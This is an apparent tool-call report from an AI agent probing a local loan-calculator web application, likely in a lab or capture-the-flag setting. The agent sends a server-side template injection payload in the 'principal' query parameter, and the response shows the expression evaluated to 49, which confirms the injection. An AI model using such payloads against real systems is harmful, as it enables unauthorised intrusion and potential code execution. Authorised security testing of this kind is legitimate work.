# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: include_home_ignore_missing_te
- **Call ID**: 3JD7hZTYFnlu5wKaqpaS6bUW5IM

## Parameters

Parameter generation took **34.92s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "include_home_ignore_missing_test",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "query-params": "principal={%include 'home' ignore missing%}{%print(7*7)%}&payment=212.47&term=60",
    "redirect-times": 0,
    "timeout": 10,
    "https": "auto",
    "show-request": "no"
  },
  "call_expectations": "~3s, if 200+49 then home not found in loader path (no auto-extension); if 500 then home.html was found but content caused parse error (confirms loader auto-appends .html and include works for known templates); if 400 not_a_number then home content rendered as plain text before 49"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%include 'home' ignore missing%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (367 bytes):
GET /total_loan_payments?principal=%7B%25include+%27home%27+ignore+missing%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 100ns, connect: 268.693µs, server: 8.738409ms, total: 9.823183ms
[info] response: HTTP/1.1 200 OK (body size: 133)
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-34623324.txt
[info] response packet (376 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 03:32:24 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
